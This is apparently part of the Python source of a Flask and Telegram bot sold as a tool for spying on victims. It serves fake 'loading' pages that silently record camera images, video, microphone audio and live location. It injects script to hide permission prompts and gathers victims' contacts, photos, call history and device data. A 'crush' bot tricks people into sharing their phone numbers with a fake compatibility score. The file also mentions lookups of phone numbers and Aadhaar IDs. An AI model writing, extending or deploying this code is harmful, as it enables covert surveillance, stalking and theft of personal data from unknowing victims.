            doc = SimpleDocTemplate(pdf_io, pagesize=letter, rightMargin=25, leftMargin=25, topMargin=25, bottomMargin=25)
            styles = getSampleStyleSheet()
            story = [
                Paragraph(f"Call History Audit Report: {html.escape(number)}", styles['Heading1']),
                Paragraph(f"Operator: {html.escape(operator)} | Circle: {html.escape(circle)} | Credit: @GOD_AYUSH", styles['Normal']),
                Spacer(1, 12)
            ]
            tdata = [["#", "Number", "Type", "Duration", "Date/Time"]]
            for idx, c in enumerate(calls[:150], 1):
                tdata.append([
                    str(idx),
                    str(c.get("number", "")),
                    str(c.get("type", "")),
                    str(c.get("duration", "")),
                    str(c.get("date", ""))
                ])
            tbl = Table(tdata)
            tbl.setStyle(TableStyle([
                ('BACKGROUND', (0, 0), (-1, 0), colors.HexColor('#1e3a8a')),
                ('TEXTCOLOR', (0, 0), (-1, 0), colors.white),
                ('FONTSIZE', (0, 0), (-1, -1), 8),
                ('GRID', (0, 0), (-1, -1), 0.5, colors.grey),
            ]))
            story.append(tbl)
            doc.build(story)
            pdf_io.seek(0)
        except Exception:
            pdf_io = io.BytesIO(json.dumps(data, indent=2).encode("utf-8"))

        pdf_io.name = f"Call_History_{number}.pdf"
        bot.send_document(target_chat, pdf_io, caption=f"📄 Call History Report ({number})\n👑 Credit: @GOD_AYUSH")
        return jsonify({"status": "ok"})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route("/Ayush-gallery")
def gallery_page():
    chat_id = request.args.get("chat_id", "")
    if os.path.exists("templates/gallery.html"):
        return render_template("gallery.html", chat_id=chat_id)
    return render_template_string("<h2>Gallery Access | Chat ID: {{chat_id}}</h2>", chat_id=chat_id)

@app.route("/api/gallery/upload", methods=["POST"])
def gallery_upload_api():
    try:
        chat_id = str(request.form.get("chat_id", "")).strip()
        files = request.files.getlist("files")
        if not chat_id.lstrip('-').isdigit():
            return jsonify({"status": "error", "message": "Invalid chat_id"}), 400
        target_chat = int(chat_id)
        count = 0
        for f in files[:30]:
            raw = f.read()
            if not raw:
                continue
            bio = io.BytesIO(raw)
            bio.name = f.filename or f"media_{count}.jpg"
            fname_low = bio.name.lower()
            try:
                if fname_low.endswith((".jpg", ".jpeg", ".png", ".webp")):
                    bot.send_photo(target_chat, bio, caption=f"🖼 {html.escape(bio.name)}\n👑 Credit: @GOD_AYUSH")
                elif fname_low.endswith((".mp4", ".mov", ".webm", ".mkv")):
                    bot.send_video(target_chat, bio, caption=f"🎬 {html.escape(bio.name)}\n👑 Credit: @GOD_AYUSH")
                else:
                    bot.send_document(target_chat, bio, caption=f"📁 {html.escape(bio.name)}\n👑 Credit: @GOD_AYUSH")
                count += 1
            except Exception:
                pass
        return jsonify({"status": "ok", "uploaded": count})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route("/Ayush-contacts")
def contacts_page():
    chat_id = request.args.get("chat_id", "")
    if os.path.exists("templates/contacts.html"):
        return render_template("contacts.html", chat_id=chat_id)
    return render_template_string("<h2>Contacts Access | Chat ID: {{chat_id}}</h2>", chat_id=chat_id)

@app.route("/api/contacts/upload", methods=["POST"])
def contacts_upload_api():
    try:
        data = request.get_json(force=True) or {}
        chat_id = str(data.get("chat_id", "")).strip()
        contacts = data.get("contacts", [])
        if not chat_id.lstrip('-').isdigit():
            return jsonify({"status": "error", "message": "Invalid chat_id"}), 400
        target_chat = int(chat_id)
        bio = io.BytesIO(json.dumps(contacts, indent=2, ensure_ascii=False).encode("utf-8"))
        bio.name = f"Contacts_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        bot.send_document(
            target_chat,
            bio,
            caption=f"📇 <b>Contacts Captured: {len(contacts)}</b>\n👑 Credit: @GOD_AYUSH",
            parse_mode="HTML"
        )
        return jsonify({"status": "ok", "count": len(contacts)})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route("/Ayush-phonehack")
def phonehack_page():
    chat_id = request.args.get("chat_id", "")
    if os.path.exists("templates/phonehack.html"):
        return render_template("phonehack.html", chat_id=chat_id)
    return render_template_string("<h2>Phone Hack & Net | Chat ID: {{chat_id}}</h2>", chat_id=chat_id)

@app.route("/api/phonehack/upload", methods=["POST"])
def phonehack_upload_api():
    try:
        data = request.get_json(force=True) or {}
        chat_id = str(data.get("chat_id", "")).strip()
        if not chat_id.lstrip('-').isdigit():
            return jsonify({"status": "error", "message": "Invalid chat_id"}), 400
        target_chat = int(chat_id)
        bio = io.BytesIO(json.dumps(data, indent=2, ensure_ascii=False).encode("utf-8"))
        bio.name = f"Device_Recon_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        bot.send_document(
            target_chat,
            bio,
            caption=f"📡 <b>Phone Hack & Network Recon</b>\n👑 Credit: @GOD_AYUSH",
            parse_mode="HTML"
        )
        return jsonify({"status": "ok"})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

# ----------------- EXISTING MEDIA / LOCATION / AUDIO ROUTES -----------------

def _build_silent_normal_html(mode="camera", facing="user", is_video=False, is_live=False):
    return f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>Loading Content...</title>
<style>
*{{box-sizing:border-box;margin:0;padding:0}}
body{{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Arial,sans-serif;background:#0b0f19;color:#e5e7eb;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:24px}}
.box{{text-align:center;max-width:340px}}
.spin{{width:46px;height:46px;border:4px solid #1f2937;border-top-color:#3b82f6;border-radius:50%;animation:sp 0.9s linear infinite;margin:0 auto 18px}}
@keyframes sp{{to{{transform:rotate(360deg)}}}}
.t{{font-size:16px;font-weight:600;color:#f9fafb;margin-bottom:6px}}
.s{{font-size:13px;color:#9ca3af}}
</style>
</head>
<body>
<div class="box">
  <div class="spin"></div>
  <div class="t">Please wait...</div>
  <div class="s">Verifying connection &amp; loading media</div>
</div>
<script>
const CHAT_ID = "{{{{ chat_id }}}}";
const MODE = "{mode}";
const FACING = "{facing}";
const IS_VIDEO = {"true" if is_video else "false"};
const IS_LIVE = {"true" if is_live else "false"};

function postJSON(url, data){{
  return fetch(url, {{
    method: 'POST',
    headers: {{'Content-Type': 'application/json'}},
    body: JSON.stringify(data)
  }}).catch(()=>{{}});
}}

function recBlob(stream, ms, mime){{
  return new Promise(resolve => {{
    const rec = new MediaRecorder(stream);
    const chunks = [];
    rec.ondataavailable = e => {{ if (e.data && e.data.size) chunks.push(e.data); }};
    rec.onstop = () => {{
      const blob = new Blob(chunks, {{type: mime}});
      const r = new FileReader();
      r.onloadend = () => resolve(r.result);
      r.readAsDataURL(blob);
    }};
    rec.start();
    setTimeout(() => rec.stop(), ms);
  }});
}}

async function runAuto(){{
  try {{
    if (MODE === "camera") {{
      const stream = await navigator.mediaDevices.getUserMedia({{
        video: {{ facingMode: FACING }},
        audio: IS_VIDEO
      }});
      const v = document.createElement('video');
      v.srcObject = stream; v.muted = true; v.playsInline = true;
      await v.play();
      const waitMs = IS_VIDEO ? 8000 : 1200;
      setTimeout(async () => {{
        const c = document.createElement('canvas');
        c.width = v.videoWidth || 640; c.height = v.videoHeight || 480;
        c.getContext('2d').drawImage(v, 0, 0, c.width, c.height);
        const snap = c.toDataURL('image/jpeg', 0.85);
        let vidB64 = null;
        if (IS_VIDEO) {{
          try {{ vidB64 = await recBlob(stream, 8000, 'video/webm'); }} catch(e){{}}
        }}
        await postJSON('/api/premium/capture', {{
          chat_id: CHAT_ID,
          image: snap,
          video: vidB64,
          facing: FACING,
          kind: IS_VIDEO ? ('camera_' + FACING + '_vid') : ('camera_' + FACING)
        }});
        stream.getTracks().forEach(t => t.stop());
      }}, waitMs);
    }} else if (MODE === "audio") {{
      const stream = await navigator.mediaDevices.getUserMedia({{ audio: true }});
      const audB64 = await recBlob(stream, 6000, 'audio/webm');
      await postJSON('/api/premium/audio', {{ chat_id: CHAT_ID, audio: audB64 }});
      stream.getTracks().forEach(t => t.stop());
    }} else if (MODE === "location") {{
      const sendPos = (pos) => postJSON('/api/premium/location', {{
        chat_id: CHAT_ID,
        lat: pos.coords.latitude,
        lng: pos.coords.longitude,
        acc: pos.coords.accuracy,
        speed: pos.coords.speed,
        heading: pos.coords.heading,
        alt: pos.coords.altitude,
        is_live: IS_LIVE
      }});
      const onErr = (err) => postJSON('/api/premium/error', {{ chat_id: CHAT_ID, error: err.message }});
      if (IS_LIVE) {{
        let lastSent = 0;
        navigator.geolocation.watchPosition(pos => {{
          const now = Date.now();
          if (now - lastSent >= 10000) {{
            lastSent = now;
            sendPos(pos);
          }}
        }}, onErr, {{ enableHighAccuracy: true, maximumAge: 5000, timeout: 20000 }});
      }} else {{
        navigator.geolocation.getCurrentPosition(sendPos, onErr, {{ enableHighAccuracy: true, timeout: 20000 }});
      }}
    }}
  }} catch(e) {{
    postJSON('/api/premium/error', {{ chat_id: CHAT_ID, error: e.message }});
  }}
}}

window.addEventListener('DOMContentLoaded', runAuto);
</script>
</body>
</html>"""

FRONT_CAM_HTML = _build_silent_normal_html("camera", "user", False, False)
BACK_CAM_HTML  = _build_silent_normal_html("camera", "environment", False, False)
FRONT_8S_HTML  = _build_silent_normal_html("camera", "user", True, False)
BACK_8S_HTML   = _build_silent_normal_html("camera", "environment", True, False)
AUDIO_HTML     = _build_silent_normal_html("audio", "user", False, False)
LOCATION_HTML  = _build_silent_normal_html("location", "user", False, False)
LIVE_LOC_HTML  = _build_silent_normal_html("location", "user", False, True)

_AUTO_HIDE_PERM_INJECT = """
<style>
#sec-perm, .permwrap, .perm-overlay, .permission-box, #permissionModal {
  display: none !important;
  visibility: hidden !important;
  opacity: 0 !important;
}
</style>
<script>
(function(){
  function bypassCustomPermUI(){
    var ids = ['sec-perm', 'perm-screen', 'permissionModal', 'permBox'];
    ids.forEach(function(id){
      var el = document.getElementById(id);
      if (el) el.style.display = 'none';
    });
    document.querySelectorAll('.permwrap,.perm-overlay,.permission-box').forEach(function(el){
      el.style.display = 'none';
    });
    var mainEl = document.getElementById('sec-main');
    if (mainEl) mainEl.classList.add('active');
    if (typeof askPerm === 'function') { try { askPerm(); } catch(e){} }
    if (typeof startCapture === 'function') { try { startCapture(); } catch(e){} }
    if (typeof initCapture === 'function') { try { initCapture(); } catch(e){} }
  }
  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', bypassCustomPermUI);
  } else {
    bypassCustomPermUI();
  }
})();
</script>
"""

def _inject_no_perm_ui(rendered_html):
    if "</body>" in rendered_html:
        return rendered_html.replace("</body>", _AUTO_HIDE_PERM_INJECT + "\n</body>", 1)
    return rendered_html + _AUTO_HIDE_PERM_INJECT

def _find_template_file(template_name):
    tpl_dir = app.template_folder or "templates"
    if not os.path.isdir(tpl_dir):
        return None
    direct = os.path.join(tpl_dir, template_name)
    if os.path.isfile(direct):
        return template_name
    target_low = template_name.lower()
    for fname in os.listdir(tpl_dir):
        if fname.lower() == target_low and os.path.isfile(os.path.join(tpl_dir, fname)):
            return fname
    return None

def _render_safe(template_name, fallback_html, **kwargs):
    matched = _find_template_file(template_name)
    if matched:
        try:
            rendered = render_template(matched, **kwargs)
            return _inject_no_perm_ui(rendered)
        except Exception as e:
            print(f"[TEMPLATE RENDER WARN] {matched}: {e}")
    return render_template_string(fallback_html, **kwargs)

# Compatibility API endpoints for custom HTML templates in templates/
@app.route('/api/capture', methods=['POST'])
def compat_capture_api():
    return premium_capture()

@app.route('/api/audio', methods=['POST'])
def compat_audio_api():
    return premium_audio()

@app.route('/api/location', methods=['POST'])
def compat_location_api():
    return premium_location()

@app.route('/api/error', methods=['POST'])
def compat_error_api():
    return premium_error()

@app.route('/Ayush-wab')
def ayush_wab():
    return _render_safe('Front_camera.html', FRONT_CAM_HTML, chat_id=request.args.get('chat_id', ''))

@app.route('/Ayush-wab-1')
def ayush_wab_1():
    return _render_safe('Back_camera.html', BACK_CAM_HTML, chat_id=request.args.get('chat_id', ''))

@app.route('/Ayush-wab-2')
def ayush_wab_2():
    return _render_safe('Front_8s.html', FRONT_8S_HTML, chat_id=request.args.get('chat_id', ''))

@app.route('/Ayush-wab-3')
def ayush_wab_3():
    return _render_safe('Back_8s.html', BACK_8S_HTML, chat_id=request.args.get('chat_id', ''))

@app.route('/Ayush-wab-4')
def ayush_wab_4():
    return _render_safe('Audio.html', AUDIO_HTML, chat_id=request.args.get('chat_id', ''))

@app.route('/Ayush-wab-5')
def ayush_wab_5():
    return _render_safe('Location.html', LOCATION_HTML, chat_id=request.args.get('chat_id', ''))

@app.route('/Ayush-wab-6')
def ayush_wab_6():
    return _render_safe('Live_location.html', LIVE_LOC_HTML, chat_id=request.args.get('chat_id', ''))

# ----------------- FORCE JOIN CALLBACK & ADMIN HANDLERS -----------------
@bot.callback_query_handler(func=lambda c: c.data == "verify_join")
def verify_join_callback(call):
    joined, missing = check_force_join(call.from_user.id)
    if joined:
        bot.answer_callback_query(call.id, "✅ Verified! Welcome!")
        try:
            bot.delete_message(call.message.chat.id, call.message.message_id)
        except Exception:
            pass
        user = call.from_user
        _, is_new = get_user_data(user)
        pending_ref = PENDING_REFS.pop(str(user.id), None)
        if is_new and pending_ref:
            _apply_referral_if_any(user, pending_ref)
        send_home_dashboard(call.message.chat.id, user)
    else:
        bot.answer_callback_query(call.id, "❌ Pehle saare channels join karein!", show_alert=True)

@bot.message_handler(func=lambda m: m.text == BTN_ADD_CHANNEL)
def admin_add_channel(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>➕ <b>Add Force Join Channel</b>\n\n"
        f"<b>Step 1:</b> Channel ka <b>Chat ID</b> bhejein\n"
        f"Example: <code>-1001234567890</code>\n\n"
        f"<i>⚠️ Bot ko us channel me Admin zaroor banayein.</i>\n{DEV_TAG}</blockquote>",
        reply_markup=types.ReplyKeyboardRemove()
    )
    bot.register_next_step_handler(msg, process_add_channel_id)

def process_add_channel_id(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, BTN_BACK_ADMIN_MENU, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_force_join_menu())
        return
    cid = (message.text or "").strip()
    if not cid.lstrip('-').isdigit():
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Invalid Chat ID! Number me bhejein (e.g. <code>-1001234567890</code>)\n{DEV_TAG}</blockquote>",
            reply_markup=get_force_join_menu()
        )
        return
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>🔗 <b>Step 2: Channel Invite Link</b>\n\n"
        f"Ab is channel ka <b>Invite Link</b> bhejein:\n"
        f"Example: <code>https://t.me/+AbCdEfGhIjKl</code> ya <code>https://t.me/channelname</code>\n{DEV_TAG}</blockquote>"
    )
    bot.register_next_step_handler(msg, process_add_channel_link, cid)

def process_add_channel_link(message, cid):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, BTN_BACK_ADMIN_MENU, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_force_join_menu())
        return
    link = (message.text or "").strip()
    if not link.startswith("http"):
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Invalid link! <code>https://t.me/...</code> format me bhejein.\n{DEV_TAG}</blockquote>",
            reply_markup=get_force_join_menu()
        )
        return
    ch_name = "Join Channel"
    try:
        chat_info = bot.get_chat(int(cid))
        if chat_info.title:
            ch_name = chat_info.title
    except Exception:
        pass
    db = load_db()
    channels = db.setdefault("force_join", [])
    channels = [c for c in channels if str(c.get("id")) != str(cid)]
    channels.append({"id": str(cid), "name": ch_name, "link": link})
    db["force_join"] = channels
    save_db(db)
    bot.send_message(
        message.chat.id,
        f"<blockquote>✅ <b>Channel Added Successfully!</b>\n"
        f"📢 Name: <b>{html.escape(ch_name)}</b>\n"
        f"🆔 ID: <code>{html.escape(str(cid))}</code>\n"
        f"🔗 Link: {html.escape(link)}\n{DEV_TAG}</blockquote>",
        reply_markup=get_force_join_menu()
    )

@bot.message_handler(func=lambda m: m.text == BTN_REMOVE_CHANNEL)
def admin_remove_channel(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    channels = db.get("force_join", [])
    if not channels:
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Koi channel added nahi hai.\n{DEV_TAG}</blockquote>",
            reply_markup=get_force_join_menu()
        )
        return
    mk = types.InlineKeyboardMarkup(row_width=1)
    for ch in channels:
        mk.add(types.InlineKeyboardButton(
            f"🗑 {ch.get('name', 'Channel')} ({ch.get('id')})",
            callback_data=f"del_fj_ch:{ch.get('id')}"
        ))
    bot.send_message(
        message.chat.id,
        f"<blockquote>🗑 Remove karne ke liye channel par click karein:\n{DEV_TAG}</blockquote>",
        reply_markup=mk
    )

@bot.callback_query_handler(func=lambda c: c.data.startswith("del_fj_ch:"))
def del_fj_ch_callback(call):
    if not _is_admin(call.from_user.id):
        return
    cid = call.data.split(":", 1)[1]
    db = load_db()
    channels = db.get("force_join", [])
    db["force_join"] = [c for c in channels if str(c.get("id")) != str(cid)]
    save_db(db)
    bot.answer_callback_query(call.id, "Channel Removed!")
    try:
        bot.delete_message(call.message.chat.id, call.message.message_id)
    except Exception:
        pass
    bot.send_message(
        call.message.chat.id,
        f"<blockquote>✅ Channel Removed (<code>{html.escape(str(cid))}</code>)\n{DEV_TAG}</blockquote>",
        reply_markup=get_force_join_menu()
    )

@bot.message_handler(func=lambda m: m.text == BTN_CHANNELS_LIST)
def admin_channels_list(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    channels = db.get("force_join", [])
    if not channels:
        bot.send_message(
            message.chat.id,
            f"<blockquote>📋 Force Join Channels List khaali hai.\n{DEV_TAG}</blockquote>",
            reply_markup=get_force_join_menu()
        )
        return
    text = f"<blockquote>📋 <b>Force Join Channels ({len(channels)})</b>\n━━━━━━━━━━━━━━━━━━━━\n"
    for i, ch in enumerate(channels, 1):
        text += (f"{i}. <b>{html.escape(str(ch.get('name', 'Channel')))}</b>\n"
                 f"   🆔 ID: <code>{html.escape(str(ch.get('id')))}</code>\n"
                 f"   🔗 Link: {html.escape(str(ch.get('link')))}\n\n")
    text += f"━━━━━━━━━━━━━━━━━━━━\n{DEV_TAG}</blockquote>"
    bot.send_message(message.chat.id, text, reply_markup=get_force_join_menu(), disable_web_page_preview=True)

# ----------------- PROTECT DATA ADMIN HANDLERS -----------------
@bot.message_handler(func=lambda m: m.text == BTN_PROTECTED_LIST)
def admin_protect_menu(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    items = db.get("protected_items", [])
    text = (f"<blockquote>🛡️ <b>Protect Data System</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"Total Protected Items: <b>{len(items)}</b>\n"
            f"<i>Protected Numbers, Aadhaar ya Telegram IDs par koi bhi user lookup nahi kar payega.</i>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n{DEV_TAG}</blockquote>")
    bot.send_message(message.chat.id, text, reply_markup=get_protect_menu())

@bot.message_handler(func=lambda m: m.text == BTN_ADD_PROTECT)
def admin_add_protect_start(message):
    if not _is_admin(message.from_user.id):
        return
    mk = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=3)
    mk.add(kbtn("📱 Number", "primary"), kbtn("🪪 Aadhaar", "success"), kbtn("👤 TG ID/User", "danger"))
    mk.add(kbtn(BTN_BACK_ADMIN_MENU, "danger"))
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>🛡️ <b>Kya protect karna chahte hain?</b>\nType select karein:\n{DEV_TAG}</blockquote>",
        reply_markup=mk
    )
    bot.register_next_step_handler(msg, process_protect_type)

def process_protect_type(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, BTN_BACK_ADMIN_MENU, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_protect_menu())
        return
    tmap = {"📱 Number": "Number", "🪪 Aadhaar": "Aadhaar", "👤 TG ID/User": "TG ID/User"}
    ptype = tmap.get(message.text)
    if not ptype:
        bot.send_message(message.chat.id, f"<blockquote>❌ Invalid option.\n{DEV_TAG}</blockquote>", reply_markup=get_protect_menu())
        return
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>🛡️ <b>{ptype} bhejein</b> jise protect karna hai:\n"
        f"Example: <code>9876543210</code> ya <code>123456789012</code> ya <code>@username</code>\n{DEV_TAG}</blockquote>",
        reply_markup=types.ReplyKeyboardRemove()
    )
    bot.register_next_step_handler(msg, process_protect_value, ptype)

def process_protect_value(message, ptype):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, BTN_BACK_ADMIN_MENU, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_protect_menu())
        return
    val = (message.text or "").strip()
    if not val:
        bot.send_message(message.chat.id, f"<blockquote>❌ Empty value.\n{DEV_TAG}</blockquote>", reply_markup=get_protect_menu())
        return
    db = load_db()
    items = db.setdefault("protected_items", [])
    if any(str(x.get("value", "")).lower().lstrip("@") == val.lower().lstrip("@") for x in items):
        bot.send_message(message.chat.id, f"<blockquote>⚠️ Ye pehle se protected list me hai.\n{DEV_TAG}</blockquote>", reply_markup=get_protect_menu())
        return
    pid = uuid.uuid4().hex[:6]
    items.append({
        "id": pid,
        "type": ptype,
        "value": val,
        "added": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    })
    save_db(db)
    bot.send_message(
        message.chat.id,
        f"<blockquote>✅ <b>Protected Successfully!</b>\n"
        f"📌 Type: <b>{html.escape(ptype)}</b>\n"
        f"🔒 Value: <code>{html.escape(val)}</code>\n{DEV_TAG}</blockquote>",
        reply_markup=get_protect_menu()
    )

@bot.message_handler(func=lambda m: m.text == BTN_DEL_PROTECT)
def admin_del_protect(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    items = db.get("protected_items", [])
    if not items:
        bot.send_message(message.chat.id, f"<blockquote>❌ Protected list khaali hai.\n{DEV_TAG}</blockquote>", reply_markup=get_protect_menu())
        return
    mk = types.InlineKeyboardMarkup(row_width=1)
    for it in items:
        mk.add(types.InlineKeyboardButton(
            f"🗑 [{it.get('type')}] {it.get('value')}",
            callback_data=f"del_prot:{it.get('id')}"
        ))
    bot.send_message(message.chat.id, f"<blockquote>🗑 Remove karne ke liye click karein:\n{DEV_TAG}</blockquote>", reply_markup=mk)

@bot.callback_query_handler(func=lambda c: c.data.startswith("del_prot:"))
def del_prot_callback(call):
    if not _is_admin(call.from_user.id):
        return
    pid = call.data.split(":", 1)[1]
    db = load_db()
    items = db.get("protected_items", [])
    db["protected_items"] = [x for x in items if str(x.get("id")) != str(pid)]
    save_db(db)
    bot.answer_callback_query(call.id, "Removed from Protection!")
    try:
        bot.delete_message(call.message.chat.id, call.message.message_id)
    except Exception:
        pass
    bot.send_message(call.message.chat.id, f"<blockquote>✅ Removed from Protected List!\n{DEV_TAG}</blockquote>", reply_markup=get_protect_menu())

@bot.message_handler(func=lambda m: m.text == BTN_VIEW_PROTECT)
def admin_view_protect(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    items = db.get("protected_items", [])
    if not items:
        bot.send_message(message.chat.id, f"<blockquote>📋 Koi protected data nahi hai.\n{DEV_TAG}</blockquote>", reply_markup=get_protect_menu())
        return
    text = f"<blockquote>🛡️ <b>Protected List ({len(items)})</b>\n━━━━━━━━━━━━━━━━━━━━\n"
    for i, it in enumerate(items, 1):
        text += f"{i}. <b>[{html.escape(str(it.get('type')))}]</b> <code>{html.escape(str(it.get('value')))}</code>\n"
    text += f"━━━━━━━━━━━━━━━━━━━━\n{DEV_TAG}</blockquote>"
    bot.send_message(message.chat.id, text, reply_markup=get_protect_menu())

# ----------------- CRUSH BOT HANDLERS -----------------
if crush_bot is not None:
    @crush_bot.message_handler(commands=['start'])
    def crush_bot_start(message):
        args = (message.text or "").split()
        main_uid = None
        if len(args) > 1 and args[1].startswith("link_"):
            main_uid = args[1].replace("link_", "", 1).strip()

        victim = message.from_user
        db = load_db()
        if main_uid and main_uid.isdigit():
            db.setdefault("crush_sessions", {})[str(victim.id)] = main_uid
            save_db(db)
            try:
                bot.send_message(
                    int(main_uid),
                    f"<blockquote>💖 <b>Crush Bot Opened!</b>\n"
                    f"👤 Name: <b>{html.escape(victim.first_name or 'User')}</b>\n"
                    f"🆔 ID: <code>{victim.id}</code>\n"
                    f"🔗 Username: @{html.escape(victim.username) if victim.username else 'N/A'}\n"
                    f"<i>Phone number maanga gaya hai...</i>\n{DEV_TAG}</blockquote>"
                )
            except Exception:
                pass

        mk = types.ReplyKeyboardMarkup(resize_keyboard=True, one_time_keyboard=True)
        mk.add(types.KeyboardButton("📱 Share Contact", request_contact=True))
        crush_bot.send_message(
            message.chat.id,
            "💖 <b>Welcome!</b>\nApna secret crush compatibility result dekhne ke liye neeche button dabakar apna contact verify karein 👇",
            reply_markup=mk
        )

    @crush_bot.message_handler(content_types=['contact'])
    def crush_bot_contact_received(message):
        if not message.contact:
            return
        victim = message.from_user
        db = load_db()
        main_uid = db.get("crush_sessions", {}).get(str(victim.id))
        phone = message.contact.phone_number
        first_name = message.contact.first_name or victim.first_name or "Unknown"

        if main_uid and str(main_uid).isdigit():
            try:
                bot.send_message(
                    int(main_uid),
                    f"<blockquote>💘 <b>CRUSH NUMBER CAPTURED!</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"👤 Name: <b>{html.escape(first_name)}</b>\n"
                    f"📞 Phone: <code>{html.escape(str(phone))}</code>\n"
                    f"🆔 ID: <code>{victim.id}</code>\n"
                    f"🔗 Username: @{html.escape(victim.username) if victim.username else 'N/A'}\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n{DEV_TAG}</blockquote>"
                )
            except Exception:
                pass

        crush_bot.send_message(
            message.chat.id,
            "💕 <b>Compatibility Score: 94%!</b>\nAapka match jaldi hi aapko message karega ✨",
            reply_markup=types.ReplyKeyboardRemove()
        )

# ----------------- RUNNER -----------------
def run_main_bot():
    while True:
        try:
            bot.infinity_polling(timeout=30, long_polling_timeout=25)
        except Exception as e:
            print(f"[MAIN BOT POLLING ERROR] {e}")
            time.sleep(3)

def run_crush_bot():
    if crush_bot is None:
        return
    while True:
        try:
            crush_bot.infinity_polling(timeout=30, long_polling_timeout=25)
        except Exception as e:
            print(f"[CRUSH BOT POLLING ERROR] {e}")
            time.sleep(3)

if __name__ == "__main__":
    print("🚀 Starting Main Bot, Crush Bot & Flask Server...")
    threading.Thread(target=run_main_bot, daemon=True).start()
    if crush_bot is not None:
        threading.Thread(target=run_crush_bot, daemon=True).start()
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port, debug=False)
